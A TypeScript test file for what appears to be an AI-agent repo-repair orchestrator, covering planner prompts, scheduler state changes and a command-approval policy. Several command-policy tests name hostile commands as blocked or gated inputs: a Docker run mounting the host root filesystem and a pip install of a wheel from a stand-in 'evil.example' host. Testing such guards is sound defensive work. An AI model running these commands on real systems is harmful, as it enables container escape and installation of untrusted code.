import * as assert from "node:assert/strict";
import * as fs from "node:fs";
import * as os from "node:os";
import * as path from "node:path";
import { describe, it } from "node:test";

import { classifyCommand } from "../../lib/gateway/command-policy";
import { runGrimoireBaseAnalysis } from "../../lib/exhume/triage";
import { createDeathCertificate } from "../../lib/exhume/death-certificate";
import { buildPlannerPrompt, synthesizeDefaultPact, verifyDeathCertificateCoverage } from "../../lib/pact/pact-planner";
import {
  RunOrchestrator,
} from "../../lib/orchestrator/run-orchestrator";
import { RuntimeHost } from "../../lib/runtime/runtime-host";
import { RunStore } from "../../lib/runs/run-store";
import { EventStore } from "../../lib/events/event-store";
import { LogStore } from "../../lib/events/log-store";
import { Scheduler } from "../../lib/scheduler/scheduler";
import type { PactTask } from "../../lib/pact/pact-parser";
import { isCommandBlocked, parsePact } from "../../lib/pact/pact-parser";
import { buildRunView } from "../../lib/ui/run-model";
import { certificateFromRun } from "../../lib/ui/certificate";

function makeTask(over: Partial<PactTask> & { id: string }): PactTask {
  return {
    title: over.id,
    role: "soul-stitcher",
    dependencies: [],
    depends: [],
    dependsOn: [],
    files: ["pyfin/options.py"],
    filesInScope: ["pyfin/options.py"],
    acceptanceCommand: "python3 -m unittest",
    accept: "python3 -m unittest",
    hard: false,
    hardFlag: false,
    hardRaw: "no",
    rules: ["M1"],
    ruleIds: ["M1"],
    line: 1,
    ...over,
  } as PactTask;
}

describe("Python resurrection, Grimoire hydration, CommandPolicy, and Scheduler fixes", () => {
  it("certificateFromRun preserves exhume.certificate language/manager and infers from commands for legacy logs", () => {
    const explicitView = buildRunView([
      {
        seq: 1,
        ts: 10,
        kind: "exhume.certificate",
        data: {
          baseSha: "abc1234",
          healthy: false,
          primaryLanguage: "python",
          packageManager: "pip",
          failureClasses: ["test_failed"],
          sha256: "a".repeat(64),
        },
      },
    ]);
    const explicitCert = certificateFromRun(explicitView, "run-explicit");
    assert.ok(explicitCert);
    assert.equal(explicitCert.primaryLanguage, "python");
    assert.equal(explicitCert.packageManager, "pip");

    const legacyPythonView = buildRunView([
      {
        seq: 1,
        ts: 10,
        kind: "command.result",
        data: { commandLine: "pip install -e .", step: "install", exitCode: 0, status: "passed" },
      },
      {
        seq: 2,
        ts: 20,
        kind: "command.result",
        data: { commandLine: "python3 -m unittest", step: "test", exitCode: 1, status: "failed" },
      },
      {
        seq: 3,
        ts: 30,
        kind: "exhume.certificate",
        data: { baseSha: "abc1234", healthy: false, failureClasses: ["test_failed"], sha256: "b".repeat(64) },
      },
    ]);
    const legacyCert = certificateFromRun(legacyPythonView, "run-legacy-py");
    assert.ok(legacyCert);
    assert.equal(legacyCert.primaryLanguage, "python");
    assert.equal(legacyCert.packageManager, "pip");
    assert.equal("primaryLanguage" in legacyPythonView.certificate!, false);
    assert.equal("packageManager" in legacyPythonView.certificate!, false);
  });

  it("runGrimoireBaseAnalysis loads missing file content from treeDir when manifestInputs pass path-only entries", async () => {
    const tmp = fs.mkdtempSync(path.join(os.tmpdir(), "grimoire-tree-hydrate-"));
    try {
      fs.mkdirSync(path.join(tmp, "pydot"), { recursive: true });
      fs.writeFileSync(
        path.join(tmp, "pydot", "__init__.py"),
        "def log_msg(x):\n    print x\n",
        "utf8"
      );
      fs.writeFileSync(path.join(tmp, "setup.py"), "from setuptools import setup\nsetup(name='pydot')\n", "utf8");

      const events: any[] = [];
      const res = await runGrimoireBaseAnalysis({
        runId: "run-hydrate-py",
        treeDir: tmp,
        files: [
          { path: "setup.py", content: "from setuptools import setup\nsetup(name='pydot')\n" },
          { path: "pydot/__init__.py" },
        ],
        events,
      });

      assert.ok(res.signalsCount >= 1, "expected M1 signal to be detected from hydrated treeDir file");
      assert.ok(
        res.signals.some((s) => s.ruleId === "M1" && s.file === "pydot/__init__.py"),
        "expected M1 signal on pydot/__init__.py"
      );
    } finally {
      fs.rmSync(tmp, { recursive: true, force: true });
    }
  });

  it("Planner prompt and createLivePlannerSessionClient emit Python-specific Pact guidance for Python repos", async () => {
    const install = { step: "install" as const, command: "pip install -e .", status: "passed" as const, exitCode: 0 };
    const build = { step: "build" as const, command: "build", status: "not run" as const, reason: "no build script" };
    const test = {
      step: "test" as const,
      command: "python3 -m unittest -v test/pydot_unittest.py",
      status: "failed" as const,
      exitCode: 1,
    };
    const dc = createDeathCertificate({
      runId: "run-py-plan",
      baseSha: "a".repeat(40),
      primaryLanguage: "python",
      packageManager: "pip",
      install,
      build,
      test,
      rows: [install, test],
    });

    const basePrompt = buildPlannerPrompt({
      runId: "run-py-plan",
      deathCertificate: dc,
      repoPath: "/tmp/repo",
      baseSha: dc.baseSha,
    });
    assert.match(basePrompt, /Primary Language:\s*python/i);
    assert.match(basePrompt, /Package Manager:\s*pip/i);
    assert.match(basePrompt, /python3 -m unittest/i);

    const fallbackPact = synthesizeDefaultPact({
      runId: "run-py-plan",
      deathCertificate: dc,
      repoPath: "/tmp/repo",
      baseSha: dc.baseSha,
    });
    assert.ok(fallbackPact.tasks.length >= 1);
    for (const task of fallbackPact.tasks) {
      assert.doesNotMatch(task.accept, /npm test/i);
      assert.match(task.accept, /python3 -m unittest/i);
    }

    const py3TestRow = {
      step: "test" as const,
      command: "python3 tests/run_tests.py",
      status: "failed" as const,
      exitCode: 1,
    };
    const py3ScriptDc = createDeathCertificate({
      runId: "run-py3-script",
      baseSha: "a".repeat(40),
      primaryLanguage: "python",
      packageManager: "pip",
      install,
      build,
      test: py3TestRow,
      rows: [install, py3TestRow],
    });
    const py3ScriptPact = synthesizeDefaultPact({
      runId: "run-py3-script",
      deathCertificate: py3ScriptDc,
      repoPath: "/tmp/repo",
      baseSha: py3ScriptDc.baseSha,
    });
    assert.equal(py3ScriptPact.tasks[0].accept, "python3 tests/run_tests.py");
    assert.equal(py3ScriptPact.tasks[0].role, "soul-stitcher");
    assert.deepEqual(py3ScriptPact.tasks[0].files, ["main.py"]);

    const cmdOnlyDc = {
      ...py3ScriptDc,
      failures: [
        {
          stage: "build",
          step: "build",
          ref: "cmd:build-timeout",
          message: "Command timed out: npm run compile",
        },
      ],
    };
    const cmdOnlyPact = synthesizeDefaultPact({
      runId: "run-cmd-only",
      deathCertificate: cmdOnlyDc as any,
      repoPath: "/tmp/repo",
      baseSha: py3ScriptDc.baseSha,
    });
    assert.match(cmdOnlyPact.tasks[0].title, /\bbuild\b/i);
    const cov = verifyDeathCertificateCoverage(cmdOnlyPact.tasks, cmdOnlyDc as any);
    assert.equal(cov.ok, true);

    const tmp = fs.mkdtempSync(path.join(os.tmpdir(), "live-py-planner-"));
    const host = new RuntimeHost({
      skipReconcile: true,
      runStore: new RunStore(path.join(tmp, "runs.db")),
      eventStore: new EventStore(path.join(tmp, "events.db")),
      logStore: new LogStore({ dir: path.join(tmp, "logs") }),
      closeStoresOnShutdown: true,
    });
    const orch = new RunOrchestrator({ host, runsDir: path.join(tmp, "runs") });
    try {
      const capturedPrompts: string[] = [];
      const chunks: string[] = [];
      const fakeSupervisor = {
        dispatchTask: async (args: { taskId: string; taskText: string }) => {
          capturedPrompts.push(args.taskText);
          chunks.push(
            "```markdown\n" +
              "- [ ] T1. Fix failing Python unittest suite\n" +
              "  - role: soul-stitcher\n" +
              "  - depends:\n" +
              "  - files: test/__init__.py, test/pydot_unittest.py\n" +
              "  - accept: python3 -m unittest -v test/pydot_unittest.py\n" +
              "  - hard: no\n" +
              "  - rules: M1\n" +
              "```\n"
          );
        },
      };

      const client = (orch as any).createLivePlannerSessionClient(
        fakeSupervisor,
        tmp,
        chunks,
        dc
      );
      await client.prompt(basePrompt);
      assert.equal(capturedPrompts.length, 1);
      assert.match(capturedPrompts[0], /NEVER create package\.json/i);
      assert.match(capturedPrompts[0], /NEVER 'npm test'/i);
      assert.doesNotMatch(
        capturedPrompts[0],
        /prefer a SINGLE 'soul-stitcher' task covering package\.json/i
      );
      assert.equal(
        isCommandBlocked("python3 -m unittest -v test/pydot_unittest.py").blocked,
        false
      );
      assert.equal(isCommandBlocked("docker run -v /:/host alpine").blocked, true);
      assert.equal(isCommandBlocked("docker run -v /data:/data alpine").blocked, true);
      assert.equal(isCommandBlocked('sh -c "docker run -v /:/host"').blocked, true);
    } finally {
      await orch.shutdown().catch(() => {});
      await host.stop({ closeStores: true }).catch(() => {});
      try {
        fs.rmSync(tmp, { recursive: true, force: true });
      } catch {}
    }
  });

  it("CommandPolicy allows local project pip installs (. and -e .) while gating arbitrary packages", () => {
    const opts = { worktreeRoot: "/workspace/repo", cwd: "/workspace/repo" };
    const allowedCases: Array<[string[], string]> = [
      [["pip", "install", "."], "pip-install-dot"],
      [["pip", "install", "-e", "."], "pip-install-editable"],
      [["pip3", "install", "."], "pip3-install-dot"],
      [["pip3", "install", "-e", "."], "pip3-install-editable"],
      [["python3", "-m", "pip", "install", "."], "python3-pip-install-dot"],
      [["python3", "-m", "pip", "install", "-e", "."], "python3-pip-install-editable"],
      [["python3", "-m", "pip", "install", "-r", "requirements.txt"], "python3-pip-install-r"],
    ];
    for (const [argv, matchedRule] of allowedCases) {
      const res = classifyCommand(argv, opts);
      assert.equal(res.classification, "allowed");
      assert.equal(res.matchedRule, matchedRule);
    }
    assert.equal(classifyCommand(["pip", "install", "requests"], opts).classification, "needs_approval");
    assert.equal(
      classifyCommand(["pip", "install", "https://evil.example/pkg.whl"], opts).classification,
      "needs_approval"
    );
  });

  it("Scheduler clears intermediate ready replacement chains when a later superseding task merges", () => {
    const scheduler = new Scheduler({
      tasks: [makeTask({ id: "T1", role: "bonesetter", files: ["requirements.txt"] })],
      approvedTaskIds: ["T1"],
    });
    scheduler.dispatchTask("T1");
    scheduler.markInReview("T1");
    scheduler.rejectTask("T1", { reason: "failed", retry: false });
    scheduler.failTask("T1", "failed");

    scheduler.addTasks([makeTask({ id: "T2", supersedes: "T1", files: ["setup.py"] })]);
    assert.equal(scheduler.getTask("T2")!.state, "ready");
    scheduler.addTasks([makeTask({ id: "T3", supersedes: "T1, T2", files: ["setup.py"] })]);
    scheduler.dispatchTask("T3");
    scheduler.markInReview("T3");
    scheduler.rejectTask("T3", { reason: "failed", retry: false });
    scheduler.failTask("T3", "failed");

    scheduler.addTasks([makeTask({ id: "T4", supersedes: "T1, T2, T3", files: ["setup.py"] })]);
    scheduler.dispatchTask("T4");
    scheduler.markInReview("T4");
    (scheduler as any).applyMerged("T4", {
      verdict: { verdict: "approve", candidateSha256: "e".repeat(64), checks: {} },
      candidateSha: "e".repeat(64),
      candidateSha256: "e".repeat(64),
      diff: "diff --git a/setup.py b/setup.py\n",
      gitMerge: {
        candidateSha: "e".repeat(64),
        integrationHeadSha: "f".repeat(64),
        ancestorVerified: true,
      },
    });
    assert.equal(scheduler.getTask("T1")!.state, "skipped");
    assert.equal(scheduler.getTask("T2")!.state, "skipped");
    assert.equal(scheduler.getTask("T3")!.state, "skipped");
  });

  it("Scheduler survives evaluateAllDependencies when a re-planned ready task has a failed dep and supersedes it on merge", () => {
    const scheduler = new Scheduler({
      tasks: [
        makeTask({ id: "T1", role: "bonesetter", files: ["package.json"] }),
        makeTask({ id: "T2", dependencies: ["T1"], files: ["index.js"] }),
      ],
      approvedTaskIds: ["T1", "T2"],
    });

    scheduler.dispatchTask("T1");
    scheduler.markInReview("T1");
    scheduler.rejectTask("T1", { reason: "failed acceptance", retry: false });
    scheduler.failTask("T1", "failed acceptance");
    assert.equal(scheduler.getTask("T1")!.state, "failed");
    assert.equal(scheduler.getTask("T2")!.state, "blocked");

    const ask = scheduler.getPendingAsks()[0];
    assert.ok(ask);
    scheduler.answerAsk(ask.askId, "re-plan");
    assert.equal(scheduler.getTask("T2")!.state, "ready");

    // Adding follow-up tasks later (e.g. during final-check re-plan) must not throw
    // "Invalid task state transition from 'ready' to 'blocked'".
    const added = scheduler.addTasks([
      makeTask({ id: "T3", supersedes: "T1, T2", files: ["package.json", "index.js"] }),
    ]);
    assert.equal(added.added.length, 1);
    assert.equal(scheduler.getTask("T2")!.state, "blocked");

    scheduler.dispatchTask("T3");
    scheduler.markInReview("T3");
    (scheduler as any).applyMerged("T3", {
      verdict: { verdict: "approve", candidateSha256: "c".repeat(64), checks: {} },
      candidateSha: "c".repeat(64),
      candidateSha256: "c".repeat(64),
      diff: "diff --git a/index.js b/index.js\n",
      gitMerge: {
        candidateSha: "c".repeat(64),
        integrationHeadSha: "d".repeat(64),
        ancestorVerified: true,
      },
    });
    assert.equal(scheduler.getTask("T1")!.state, "skipped");
    assert.equal(scheduler.getTask("T2")!.state, "skipped");
  });

  it("createLivePlannerSessionClient promotes bonesetter tasks with non-manifest files to soul-stitcher and preserves supersedes", async () => {
    const tmp = fs.mkdtempSync(path.join(os.tmpdir(), "live-role-norm-"));
    const host = new RuntimeHost({
      skipReconcile: true,
      runStore: new RunStore(path.join(tmp, "runs.db")),
      eventStore: new EventStore(path.join(tmp, "events.db")),
      logStore: new LogStore({ dir: path.join(tmp, "logs") }),
      closeStoresOnShutdown: true,
    });
    const orch = new RunOrchestrator({ host, runsDir: path.join(tmp, "runs") });
    try {
      const captured: string[] = [];
      const chunks: string[] = [];
      const replanSupervisor = {
        dispatchTask: async (args: { taskText: string }) => {
          captured.push(args.taskText);
          chunks.push(
            "```markdown\n" +
              "- [ ] T3. Repair requirements and test aliases together\n" +
              "  - role: bonesetter\n" +
              "  - depends:\n" +
              "  - files: requirements.txt, tests/test_pyfin.py\n" +
              "  - accept: python3 -m unittest -v tests/__init__.py tests/test_pyfin.py\n" +
              "  - hard: no\n" +
              "  - rules: M1, M2\n" +
              "  - supersedes: T1, T2\n" +
              "```\n"
          );
        },
      };

      const replanClient = (orch as any).createLivePlannerSessionClient(
        replanSupervisor,
        tmp,
        chunks,
        undefined,
        { allowSupersedes: true, existingTaskIds: ["T1", "T2"], isReplan: true }
      );
      const rendered = await replanClient.prompt("Re-plan evidence");
      assert.match(captured[0], /ONLY for root manifest\/lockfile-only tasks/);
      assert.match(rendered, /- role: soul-stitcher/);
      assert.match(rendered, /- supersedes: T1, T2/);
      assert.doesNotMatch(rendered, /- role: bonesetter/);
      const parsed = parsePact(rendered, {
        allowSupersedes: true,
        existingTaskIds: ["T1", "T2"],
      });
      assert.equal(parsed.ok, true);
      assert.equal(parsed.tasks[0]?.role, "soul-stitcher");
      assert.equal(parsed.tasks[0]?.supersedes, "T1, T2");
    } finally {
      await orch.shutdown().catch(() => {});
      await host.stop({ closeStores: true }).catch(() => {});
      try {
        fs.rmSync(tmp, { recursive: true, force: true });
      } catch {}
    }
  });

  it("buildReplanEvidence includes blocked dependents files and Scheduler deduplicates blocked asks", async () => {
    const tmp = fs.mkdtempSync(path.join(os.tmpdir(), "replan-blocked-dedup-"));
    const host = new RuntimeHost({
      skipReconcile: true,
      runStore: new RunStore(path.join(tmp, "runs.db")),
      eventStore: new EventStore(path.join(tmp, "events.db")),
      logStore: new LogStore({ dir: path.join(tmp, "logs") }),
      closeStoresOnShutdown: true,
    });
    const orch = new RunOrchestrator({ host, runsDir: path.join(tmp, "runs") });
    try {
      const scheduler = new Scheduler({
        tasks: [
          makeTask({
            id: "T1",
            role: "bonesetter",
            files: ["requirements.txt"],
            filesInScope: ["requirements.txt"],
          }),
          makeTask({
            id: "T2",
            role: "soul-stitcher",
            dependencies: ["T1"],
            files: ["setup.py", "pyfin/pyfin.py", "tests/test_pyfin.py"],
            filesInScope: ["setup.py", "pyfin/pyfin.py", "tests/test_pyfin.py"],
          }),
        ],
        approvedTaskIds: ["T1", "T2"],
      });
      scheduler.dispatchTask("T1");
      scheduler.markInReview("T1");
      scheduler.rejectTask("T1", { reason: "failed acceptance", retry: false });
      scheduler.failTask("T1", "failed acceptance");
      assert.equal(scheduler.getPendingAsks().length, 1);

      const ev = (orch as any).buildReplanEvidence(
        "run-dedup-1",
        scheduler,
        scheduler.getTask("T1")
      );
      assert.match(ev.prompt, /T2 \(soul-stitcher\).*setup\.py, pyfin\/pyfin\.py, tests\/test_pyfin\.py/);
      assert.match(ev.prompt, /role: soul-stitcher/);

      // Re-evaluating dependencies during addTasks must not emit a duplicate ask for already-blocked T2.
      scheduler.addTasks([
        makeTask({
          id: "T3",
          role: "soul-stitcher",
          supersedes: "T1, T2",
          files: ["requirements.txt", "setup.py", "pyfin/pyfin.py", "tests/test_pyfin.py"],
        }),
      ]);
      assert.equal(scheduler.getPendingAsks().length, 1);

      // When emitting ask.raised fails initially, a subsequent evaluateAllDependencies retries it
      // until emission succeeds and then deduplicates further evaluations.
      let failFirstBlockedEmit = true;
      const askEmissions: string[] = [];
      const retryScheduler = new Scheduler({
        tasks: [
          makeTask({ id: "T1", role: "bonesetter", files: ["requirements.txt"] }),
          makeTask({ id: "T2", role: "soul-stitcher", dependencies: ["T1"], files: ["app.py"] }),
        ],
        approvedTaskIds: ["T1", "T2"],
        emit: (ev) => {
          if (ev.kind === "ask.raised") {
            if (failFirstBlockedEmit) {
              failFirstBlockedEmit = false;
              throw new Error("transient emit failure");
            }
            askEmissions.push(String((ev.data as any)?.askId ?? ""));
          }
        },
      });
      retryScheduler.dispatchTask("T1");
      retryScheduler.markInReview("T1");
      retryScheduler.rejectTask("T1", { reason: "failed acceptance", retry: false });
      retryScheduler.failTask("T1", "failed acceptance");
      assert.equal(retryScheduler.getPendingAsks().length, 1);
      assert.equal(askEmissions.length, 0);

      // First addTasks retries the unconfirmed ask; second addTasks suppresses duplicate emission.
      retryScheduler.addTasks([makeTask({ id: "T3", supersedes: "T1, T2", files: ["app.py"] })]);
      assert.equal(askEmissions.length, 1);
      assert.equal(retryScheduler.getPendingAsks().length, 1);
      retryScheduler.addTasks([makeTask({ id: "T4", files: ["app.py"] })]);
      assert.equal(askEmissions.length, 1);

      // Async Promise rejection removes in-flight status and schedules a bounded retry,
      // while confirmed async emissions remain deduplicated.
      let failFirstAsyncEmit = true;
      const asyncAskEmissions: string[] = [];
      const asyncScheduler = new Scheduler({
        tasks: [
          makeTask({ id: "T1", role: "bonesetter", files: ["requirements.txt"] }),
          makeTask({ id: "T2", role: "soul-stitcher", dependencies: ["T1"], files: ["app.py"] }),
        ],
        approvedTaskIds: ["T1", "T2"],
        emit: async (ev) => {
          if (ev.kind === "ask.raised") {
            if (failFirstAsyncEmit) {
              failFirstAsyncEmit = false;
              throw new Error("transient async rejection");
            }
            asyncAskEmissions.push(String((ev.data as any)?.askId ?? ""));
          }
        },
      });
      asyncScheduler.dispatchTask("T1");
      asyncScheduler.markInReview("T1");
      asyncScheduler.rejectTask("T1", { reason: "failed acceptance", retry: false });
      asyncScheduler.failTask("T1", "failed acceptance");
      await new Promise((r) => setTimeout(r, 80));
      assert.equal(asyncAskEmissions.length, 1);
      assert.equal(asyncScheduler.getPendingAsks().length, 1);
      asyncScheduler.addTasks([makeTask({ id: "T3", supersedes: "T1, T2", files: ["app.py"] })]);
      await Promise.resolve();
      assert.equal(asyncAskEmissions.length, 1);
    } finally {
      await orch.shutdown().catch(() => {});
      await host.stop({ closeStores: true }).catch(() => {});
      try {
        fs.rmSync(tmp, { recursive: true, force: true });
      } catch {}
    }
  });
});
